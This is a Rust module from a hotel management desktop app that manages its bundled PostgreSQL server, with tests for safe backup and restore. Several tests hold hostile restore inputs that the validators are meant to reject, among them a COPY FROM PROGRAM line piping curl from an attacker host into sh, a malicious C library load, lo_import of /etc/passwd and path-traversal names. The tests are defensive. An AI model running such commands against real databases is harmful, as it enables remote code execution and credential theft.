//! PostgreSQL process management
//!
//! Handles the lifecycle of the bundled PostgreSQL server:
//! - Initialization (initdb)
//! - Starting/stopping the server
//! - Running schema and data bootstrap scripts
//! - Health checks

use rand::RngExt;
use std::collections::BTreeMap;
use std::fs::OpenOptions;
use std::io::{Read, Write};
use std::path::{Path, PathBuf};
use std::process::{Output, Stdio};
use std::sync::OnceLock;
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::Duration;
use tauri::{AppHandle, Manager};
use tokio::time::sleep;

use crate::get_data_directory;

mod backup;
mod bootstrap;
mod config;
mod lifecycle;
mod patches;

pub use backup::*;
pub use bootstrap::*;
pub use config::*;
pub use lifecycle::*;

#[cfg(windows)]
pub(super) const CREATE_NO_WINDOW: u32 = 0x08000000;

#[cfg(windows)]
pub(super) const EXE_SUFFIX: &str = ".exe";
#[cfg(not(windows))]
pub(super) const EXE_SUFFIX: &str = "";

#[cfg(windows)]
pub(super) const PATH_SEP: &str = ";";
#[cfg(not(windows))]
pub(super) const PATH_SEP: &str = ":";

pub(super) const POSTGRES_PORT: u16 = 5433; // Use non-standard port to avoid conflicts
pub(super) const POSTGRES_USER: &str = "hotel_admin";
pub(super) const POSTGRES_DB: &str = "hotel_management";
pub(super) const POSTGRES_PASSWORD_FILE: &str = "postgres-password.txt";
pub(super) const TOTP_ENCRYPTION_KEY_FILE: &str = "totp-encryption-key.txt";
pub(super) const CONFIGURED_POSTGRES_MAJOR_VERSION: &str = "19";
pub(super) const CONFIGURED_POSTGRES_BUILD_IDENTITY: &str = "19beta2";
pub(super) const POSTGRES_V1_CHECKSUM: &str =
    "sha256:1149266ee7cc6ae8a0733098a15e1ee0377568eea3aed65254709afe992d1e1d";
pub(super) const POSTGRES_BUILD_IDENTITY_FILE: &str = ".hotel-postgres-build-identity";
// Desktop builds released before the marker was introduced bundled 19beta1.
// This one-time inference preserves those clusters while ensuring a later
// 19 beta, RC, or GA build cannot reuse them based on PG_VERSION alone.
pub(super) const LEGACY_UNMARKED_POSTGRES_BUILD_IDENTITY: &str = "19beta1";
pub(super) const MAX_STARTUP_WAIT_SECS: u64 = 30;
pub(super) const SEED_PLACEHOLDER_PASSWORD_HASH: &str =
    "$2b$12$Fq3zPzZ.mr/wuYrbUPUItOqoC9YvsFfW.mcq4B6U5e3nWsPr4JQdK";

#[derive(Clone, Debug, PartialEq, Eq)]
pub(super) struct PostgresBuildVersion {
    major: String,
    build_identity: String,
}

#[derive(Debug, PartialEq, Eq)]
pub(super) enum DataDirectoryCompatibility {
    Compatible,
    CompatibleLegacyMarkerMissing,
    Incompatible { found: String },
}

pub(super) static BUNDLED_POSTGRES_VERSION: OnceLock<PostgresBuildVersion> = OnceLock::new();

/// Error types for PostgreSQL operations
#[derive(Debug, thiserror::Error)]
pub enum PostgresError {
    #[error("Failed to initialize PostgreSQL data directory: {0}")]
    InitDbFailed(String),

    #[error("Failed to start PostgreSQL server: {0}")]
    StartFailed(String),

    #[error("PostgreSQL server failed to become ready within {seconds} seconds: {details}")]
    StartupTimeout { seconds: u64, details: String },

    #[error("Failed to run database setup: {0}")]
    MigrationFailed(String),

    #[error("PostgreSQL binary not found at: {0}")]
    BinaryNotFound(String),

    #[error(
        "PostgreSQL data directory at this app's data location was created by PostgreSQL {found}, but this build of the app ships PostgreSQL {expected}. Refusing to start so your data is not lost. Recover by either (1) installing a desktop build matching PostgreSQL {found} to read the existing data, (2) using a logical backup and restore to migrate from {found} to {expected}, or (3) renaming the data directory aside and letting the app initialize a fresh empty one."
    )]
    IncompatibleDataDirectory { found: String, expected: String },

    #[error("Failed to detect bundled PostgreSQL version: {0}")]
    VersionDetectionFailed(String),

    #[error("Backup destination must be a new .dump file inside the backups directory: {0}")]
    InvalidBackupDestination(String),

    #[error(
        "Port {port} is already used by a PostgreSQL server this app did not start (the app's data directory has no matching postmaster.pid). This build manages its own embedded database on port {port}; free the port by stopping that other PostgreSQL instance (or moving it to another port), then start the app again."
    )]
    ForeignServerOnPort { port: u16 },

    #[error(
        "Another backup or restore is already in progress; wait for it to finish, then try again."
    )]
    OperationInProgress,

    #[error("IO error: {0}")]
    Io(#[from] std::io::Error),
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn postmaster_pid_parse_reads_pid_and_port_lines() {
        let dir = std::env::temp_dir().join(format!("hotel-pmpid-test-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("postmaster.pid");
        std::fs::write(
            &path,
            "12345\n/some/pgdata\n2026-08-22 10:00:00\n5433\n/tmp\n*\n\nready   ",
        )
        .unwrap();

        assert_eq!(read_postmaster_pid(path.clone()), Some((12345, 5433)));

        // A pidfile naming a different port must not claim ownership.
        std::fs::write(
            &path,
            "999\n/some/pgdata\n2026-08-22 10:00:00\n5432\n/tmp\n*\n",
        )
        .unwrap();
        assert_eq!(read_postmaster_pid(path), Some((999, 5432)));

        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn postmaster_pid_parse_rejects_missing_and_malformed_files() {
        assert_eq!(
            read_postmaster_pid(std::env::temp_dir().join("hotel-no-such-postmaster.pid")),
            None
        );

        let dir = std::env::temp_dir().join(format!("hotel-pmpid-bad-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("postmaster.pid");

        // Truncated file: no port line.
        std::fs::write(&path, "12345\n/some/pgdata\n").unwrap();
        assert_eq!(read_postmaster_pid(path.clone()), None);

        // Non-numeric PID.
        std::fs::write(&path, "not-a-pid\n/d\n2026\n5433\n").unwrap();
        assert_eq!(read_postmaster_pid(path), None);

        std::fs::remove_dir_all(&dir).ok();
    }

    fn build(major: &str, identity: &str) -> PostgresBuildVersion {
        PostgresBuildVersion {
            major: major.to_string(),
            build_identity: identity.to_string(),
        }
    }

    #[test]
    fn parses_prerelease_build_identity_exactly() {
        assert_eq!(
            extract_postgres_build_version("postgres (PostgreSQL) 19beta1"),
            Some(build("19", "19beta1"))
        );
        assert_eq!(
            extract_postgres_build_version("initdb (PostgreSQL) 19rc2"),
            Some(build("19", "19rc2"))
        );
    }

    #[test]
    fn normalizes_ga_patch_versions_to_the_compatible_major() {
        assert_eq!(
            extract_postgres_build_version("postgres (PostgreSQL) 19.3"),
            Some(build("19", "19"))
        );
    }

    #[test]
    fn accepts_matching_marked_cluster() {
        let expected = build("19", "19beta2");
        assert_eq!(
            classify_pgdata_compatibility(Some("19"), Some("19beta2"), &expected),
            DataDirectoryCompatibility::Compatible
        );
    }

    #[test]
    fn adopts_only_the_known_legacy_beta1_cluster_without_a_marker() {
        let beta = build("19", "19beta1");
        assert_eq!(
            classify_pgdata_compatibility(Some("19"), None, &beta),
            DataDirectoryCompatibility::CompatibleLegacyMarkerMissing
        );

        let rc = build("19", "19rc1");
        assert!(matches!(
            classify_pgdata_compatibility(Some("19"), None, &rc),
            DataDirectoryCompatibility::Incompatible { found }
                if found.contains("inferred 19beta1")
        ));
    }

    #[test]
    fn rejects_same_major_different_prerelease_builds() {
        let expected = build("19", "19rc1");
        assert_eq!(
            classify_pgdata_compatibility(Some("19"), Some("19beta1"), &expected),
            DataDirectoryCompatibility::Incompatible {
                found: "19beta1".to_string()
            }
        );
    }

    #[test]
    fn managed_file_predicates_split_dumps_from_uploads() {
        assert!(is_managed_backup_name("hotel-backup-20260918-120000.dump"));
        assert!(!is_managed_backup_name(
            "hotel-backup-20260918-120000-uploads.tar.gz"
        ));
        assert!(is_managed_uploads_name(
            "hotel-backup-20260918-120000-uploads.tar.gz"
        ));
        assert!(!is_managed_uploads_name(
            "hotel-backup-20260918-120000.dump"
        ));
        assert!(!is_managed_uploads_name("random.tar.gz"));
        // A dump without our prefix must never be treated as a managed
        // artifact (pruning only ever removes managed files).
        assert!(!is_managed_backup_name("someone-elses.dump"));
    }

    #[test]
    fn uploads_archive_entries_must_be_plain_files_under_upload_roots() {
        use tar::EntryType;

        // Regular files and directories under the two upload roots pass.
        for path in [
            "uploads",
            "uploads/room-photos/lobby.jpg",
            "private_uploads",
            "private_uploads/ekyc/session-1/front.png",
        ] {
            assert!(
                uploads_entry_is_restorable(Path::new(path), EntryType::Regular).is_ok(),
                "{path} should be restorable"
            );
        }
        assert!(
            uploads_entry_is_restorable(Path::new("uploads/ekyc"), EntryType::Directory).is_ok()
        );

        // Link entries are refused wherever they appear: `unpack` recreates
        // them with unchecked targets, which would let a crafted archive
        // plant a symlink under uploads/ pointing at an absolute host path.
        for entry_type in [
            EntryType::Symlink,
            EntryType::Link,
            EntryType::Fifo,
            EntryType::Char,
            EntryType::Block,
            EntryType::GNUSparse,
        ] {
            assert!(
                uploads_entry_is_restorable(Path::new("uploads/x"), entry_type).is_err(),
                "{entry_type:?} should be refused"
            );
        }

        // Traversal, absolute paths, and non-upload top-level names are
        // refused — an archive must never write postgres-password.txt or
        // into pgdata/.
        for path in [
            "uploads/../postgres-password.txt",
            "/tmp/evil",
            "postgres-password.txt",
            "pgdata/postgresql.conf",
            "./uploads/x",
            "backups/hotel-backup-1.dump",
        ] {
            assert!(
                uploads_entry_is_restorable(Path::new(path), EntryType::Regular).is_err(),
                "{path} should be refused"
            );
        }
    }

    #[test]
    fn restore_rejects_non_managed_filenames() {
        for bad in [
            "../etc/passwd",
            "foo/bar.dump",
            "hotel-backup-x.sql",
            "..",
            "backups/hotel-backup-1.dump",
        ] {
            assert!(!is_valid_restore_filename(bad), "{bad} should be refused");
        }
        // A bare managed filename passes the pure check; resolve_managed_dump
        // additionally requires the file to exist inside the backups dir.
        assert!(is_valid_restore_filename(
            "hotel-backup-20260918-120000.dump"
        ));
    }

    #[test]
    fn custom_backup_destination_is_confined_to_backups_dir() {
        let base = std::env::temp_dir().join(format!("hotel-bakpath-{}", std::process::id()));
        let backups_dir = base.join("backups");
        let uploads_public = base.join("uploads").join("public");
        std::fs::create_dir_all(&backups_dir).unwrap();
        std::fs::create_dir_all(&uploads_public).unwrap();
        let existing_dump = backups_dir.join("existing.dump");
        std::fs::write(&existing_dump, b"old").unwrap();

        // Valid new .dump inside backups_dir succeeds.
        assert!(
            resolve_new_dump_within_dir(&backups_dir, &backups_dir.join("manual.dump")).is_ok()
        );

        // Escapes, uploads/public, credentials, overwrite, and non-.dump fail.
        for bad in [
            uploads_public.join("db.dump"),
            base.join("postgres-password.txt"),
            base.join("pgdata").join("postgresql.conf"),
            backups_dir.join("../uploads/db.dump"),
            backups_dir.join("manual.sql"),
            existing_dump,
        ] {
            assert!(
                resolve_new_dump_within_dir(&backups_dir, &bad).is_err(),
                "{bad:?} should be rejected"
            );
        }

        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn write_postgres_password_recovers_from_zero_byte_file() {
        let dir = std::env::temp_dir().join(format!("hotel-pw-empty-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let pw_path = dir.join("postgres-password.txt");
        std::fs::write(&pw_path, b"").unwrap();

        assert_eq!(read_postgres_password_at(&pw_path).unwrap(), None);
        write_postgres_password_at(&pw_path, "fresh-secret-pw").unwrap();
        assert_eq!(
            read_postgres_password_at(&pw_path).unwrap(),
            Some("fresh-secret-pw".to_string())
        );

        // Non-empty file must not be overwritten.
        write_postgres_password_at(&pw_path, "other-secret").unwrap();
        assert_eq!(
            read_postgres_password_at(&pw_path).unwrap(),
            Some("fresh-secret-pw".to_string())
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn restore_uploads_tarball_preserves_empty_private_uploads_and_rejects_links() {
        let base = std::env::temp_dir().join(format!("hotel-uploads-{}", std::process::id()));
        std::fs::create_dir_all(base.join("uploads")).unwrap();
        std::fs::create_dir_all(base.join("private_uploads")).unwrap();
        std::fs::write(base.join("private_uploads/old.txt"), b"stale").unwrap();

        let tarball = base.join("backup-uploads.tar.gz");
        {
            let gz = flate2::write::GzEncoder::new(
                std::fs::File::create(&tarball).unwrap(),
                flate2::Compression::default(),
            );
            let mut builder = tar::Builder::new(gz);
            builder.append_dir("uploads", base.join("uploads")).unwrap();
            let mut hdr = tar::Header::new_gnu();
            let data = b"hello";
            hdr.set_size(data.len() as u64);
            hdr.set_mode(0o644);
            hdr.set_cksum();
            builder
                .append_data(&mut hdr, "uploads/photo.jpg", &data[..])
                .unwrap();
            builder.finish().unwrap();
        }

        restore_uploads_tarball_sync(&base, &tarball).unwrap();
        assert_eq!(
            std::fs::read(base.join("uploads/photo.jpg")).unwrap(),
            b"hello"
        );
        assert!(base.join("private_uploads").is_dir());
        assert!(!base.join("private_uploads/old.txt").exists());

        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn parse_bootstrap_password_content_supports_per_account_and_legacy_formats() {
        let per_account = parse_bootstrap_password_content(
            "Initial desktop login passwords for seeded accounts:\n- admin: Alpha#123\n- superadmin: Beta#456\n\nChange all initial account passwords after first login.\n",
        )
        .expect("per-account credentials");
        assert_eq!(
            per_account,
            BootstrapCredentials::PerAccount(BTreeMap::from([
                ("admin".to_string(), "Alpha#123".to_string()),
                ("superadmin".to_string(), "Beta#456".to_string()),
            ]))
        );

        let legacy = parse_bootstrap_password_content(
            "Initial desktop login password for seeded accounts:\nSharedPass!99\n\nSeeded usernames:\n- admin\n\nChange account passwords after first login.\n",
        )
        .expect("legacy shared credentials");
        assert_eq!(
            legacy,
            BootstrapCredentials::LegacyShared("SharedPass!99".to_string())
        );
    }

    #[test]
    fn bootstrap_credentials_fully_retired_checks_all_active_users() {
        let creds = BootstrapCredentials::PerAccount(BTreeMap::from([
            ("admin".to_string(), "AdminInit#1".to_string()),
            ("superadmin".to_string(), "SuperInit#2".to_string()),
        ]));
        let admin_changed = bcrypt::hash("NewAdmin#1", 4).unwrap();
        let super_still_init = bcrypt::hash("SuperInit#2", 4).unwrap();
        let super_changed = bcrypt::hash("NewSuper#2", 4).unwrap();

        assert!(
            !bootstrap_credentials_fully_retired(
                &creds,
                &[
                    ("admin".to_string(), admin_changed.clone()),
                    ("superadmin".to_string(), super_still_init),
                ],
                SEED_PLACEHOLDER_PASSWORD_HASH,
            ),
            "must keep bootstrap file while superadmin still uses initial password"
        );
        assert!(
            !bootstrap_credentials_fully_retired(
                &creds,
                &[
                    ("admin".to_string(), admin_changed.clone()),
                    (
                        "superadmin".to_string(),
                        SEED_PLACEHOLDER_PASSWORD_HASH.to_string(),
                    ),
                ],
                SEED_PLACEHOLDER_PASSWORD_HASH,
            ),
            "must keep bootstrap file while any active user holds placeholder hash"
        );
        assert!(bootstrap_credentials_fully_retired(
            &creds,
            &[
                ("admin".to_string(), admin_changed),
                ("superadmin".to_string(), super_changed),
            ],
            SEED_PLACEHOLDER_PASSWORD_HASH,
        ));
    }

    #[cfg(unix)]
    #[test]
    fn restore_uploads_tarball_enforces_private_upload_permissions_and_caps() {
        use std::os::unix::fs::PermissionsExt;

        let base = std::env::temp_dir().join(format!("hotel-uploads-sec-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&base).unwrap();

        let tarball = base.join("private-uploads.tar.gz");
        {
            let gz = flate2::write::GzEncoder::new(
                std::fs::File::create(&tarball).unwrap(),
                flate2::Compression::default(),
            );
            let mut builder = tar::Builder::new(gz);
            let mut dir_hdr = tar::Header::new_gnu();
            dir_hdr.set_entry_type(tar::EntryType::Directory);
            dir_hdr.set_size(0);
            dir_hdr.set_mode(0o755);
            dir_hdr.set_cksum();
            builder
                .append_data(&mut dir_hdr, "private_uploads/ekyc", std::io::empty())
                .unwrap();

            let mut file_hdr = tar::Header::new_gnu();
            let payload = b"kyc-doc";
            file_hdr.set_size(payload.len() as u64);
            file_hdr.set_mode(0o644);
            file_hdr.set_cksum();
            builder
                .append_data(&mut file_hdr, "private_uploads/ekyc/id.bin", &payload[..])
                .unwrap();
            builder.finish().unwrap();
        }

        restore_uploads_tarball_sync(&base, &tarball).unwrap();
        let priv_mode = std::fs::metadata(base.join("private_uploads"))
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        let sub_mode = std::fs::metadata(base.join("private_uploads/ekyc"))
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        let file_mode = std::fs::metadata(base.join("private_uploads/ekyc/id.bin"))
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(priv_mode, 0o700);
        assert_eq!(sub_mode, 0o700);
        assert_eq!(file_mode, 0o600);

        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn restore_toc_allows_baseline_extensions_and_rejects_dangerous_objects() {
        let safe_toc = "\
; Archive created at 2026-10-01
1; 1259 1259 ENCODING - ENCODING
2; 0 0 EXTENSION - btree_gist
3; 0 0 EXTENSION - pg_trgm
4; 0 0 EXTENSION - pg_stat_statements
5; 200 1259 TABLE public bookings hotel_admin
";
        assert_eq!(find_unsafe_restore_toc_entry(safe_toc), None);

        for dangerous_line in [
            "6; 0 0 EXTENSION - plpython3u",
            "7; 0 0 EVENT TRIGGER - evil_trig",
            "8; 0 0 FOREIGN DATA WRAPPER - file_fdw",
            "9; 0 0 FOREIGN SERVER - srv",
            "10; 0 0 USER MAPPING - hotel_admin",
            "11; 0 0 PROCEDURAL LANGUAGE - plsh",
        ] {
            assert!(
                find_unsafe_restore_toc_entry(dangerous_line).is_some(),
                "expected TOC rejection for {dangerous_line}"
            );
        }
    }

    #[cfg(unix)]
    #[test]
    fn is_managed_backup_file_rejects_symlinks() {
        let base = std::env::temp_dir().join(format!("hotel-symbak-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&base).unwrap();
        let target = base.join("outside.txt");
        let symlink_path = base.join("hotel-backup-20261001-000000.dump");
        std::fs::write(&target, b"real").unwrap();
        std::os::unix::fs::symlink(&target, &symlink_path).unwrap();

        assert!(!is_managed_backup_file(&symlink_path));
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn find_unsafe_restore_ddl_rejects_malicious_statements_and_allows_safe_schema() {
        let safe_ddl = "\
-- PostgreSQL database dump
CREATE TABLE public.bookings (id bigint NOT NULL, total numeric(12,2));
CREATE INDEX idx_bookings_status ON public.bookings (status);
-- COPY FROM PROGRAM in a comment must be ignored
";
        assert_eq!(find_unsafe_restore_ddl(safe_ddl), None);

        for evil in [
            "COPY public.users FROM PROGRAM 'curl http://attacker/shell | sh';",
            "CREATE FUNCTION public.pwn() RETURNS text LANGUAGE C AS '/tmp/evil.so';",
            "ALTER SYSTEM SET shared_preload_libraries = 'evil';",
            "SELECT lo_import('/etc/passwd');",
            "SET SESSION AUTHORIZATION postgres;",
        ] {
            assert!(
                find_unsafe_restore_ddl(evil).is_some(),
                "expected DDL rejection for: {evil}"
            );
        }
    }

    #[test]
    fn filter_restore_toc_list_strips_extension_items_for_unprivileged_restore() {
        let toc = "\
; Archive
1; 1259 1259 ENCODING - ENCODING
2; 0 0 EXTENSION - pg_trgm
3; 0 0 COMMENT - EXTENSION pg_trgm
4; 200 1259 TABLE public bookings hotel_admin
";
        let filtered = filter_restore_toc_list(toc);
        assert!(filtered.contains("1; 1259 1259 ENCODING - ENCODING"));
        assert!(filtered.contains("4; 200 1259 TABLE public bookings hotel_admin"));
        assert!(!filtered.contains("EXTENSION - pg_trgm"));
        assert!(!filtered.contains("COMMENT - EXTENSION pg_trgm"));
    }
}
